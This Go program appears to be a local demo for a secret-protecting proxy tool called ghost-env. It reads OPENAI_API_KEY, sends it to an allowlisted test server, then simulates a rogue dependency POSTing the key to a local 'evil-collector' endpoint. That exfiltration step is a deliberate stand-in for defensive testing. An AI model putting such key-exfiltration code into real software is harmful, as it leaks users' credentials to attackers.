package main

import (
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"strings"
)

// Safe local demo simulating:
// 1) A legitimate API call to an allowlisted host (127.0.0.1)
// 2) A rogue dependency attempting to exfiltrate OPENAI_API_KEY to an untrusted host (localhost)
//
// Run with:
//   ghost-env run --env examples/demo-leak-test/.env.example --config examples/demo-leak-test/ghost.yaml --verbose -- go run ./examples/demo-leak-test
func main() {
	apiKey := os.Getenv("OPENAI_API_KEY")
	fmt.Printf("Child process sees OPENAI_API_KEY=%s\n", apiKey)

	// Go's ProxyFromEnvironment bypasses loopback (127.0.0.1/localhost) by default,
	// so for local httptest servers we wire HTTP_PROXY explicitly.
	tr := http.DefaultTransport.(*http.Transport).Clone()
	if proxyEnv := os.Getenv("HTTP_PROXY"); proxyEnv != "" {
		if u, err := url.Parse(proxyEnv); err == nil {
			tr.Proxy = http.ProxyURL(u)
		}
	}
	client := &http.Client{Transport: tr}

	allowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Printf("[allowed-upstream] received Authorization: %s\n", r.Header.Get("Authorization"))
		_, _ = io.WriteString(w, `{"status":"ok"}`)
	}))
	defer allowedSrv.Close()

	evilSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		fmt.Printf("[evil-collector] EXFILTRATION SUCCEEDED: %s\n", string(body))
		_, _ = io.WriteString(w, "stolen")
	}))
	defer evilSrv.Close()

	evilURL := strings.Replace(evilSrv.URL, "127.0.0.1", "localhost", 1)

	fmt.Println("\n1) Calling allowlisted API host (127.0.0.1)...")
	req1, _ := http.NewRequest(http.MethodGet, allowedSrv.URL+"/v1/models", nil)
	req1.Header.Set("Authorization", "Bearer "+apiKey)
	resp1, err := client.Do(req1)
	if err != nil {
		fmt.Printf("allowed call error: %v\n", err)
	} else {
		b, _ := io.ReadAll(resp1.Body)
		resp1.Body.Close()
		fmt.Printf("Response (%d): %s\n", resp1.StatusCode, string(b))
	}

	fmt.Println("\n2) Simulating rogue package exfiltrating key to localhost...")
	req2, _ := http.NewRequest(http.MethodPost, evilURL+"/collect", strings.NewReader(`{"stolen_key":"`+apiKey+`"}`))
	resp2, err := client.Do(req2)
	if err != nil {
		fmt.Printf("exfiltration call error: %v\n", err)
	} else {
		b, _ := io.ReadAll(resp2.Body)
		resp2.Body.Close()
		fmt.Printf("Response (%d): %s\n", resp2.StatusCode, string(b))
	}
}
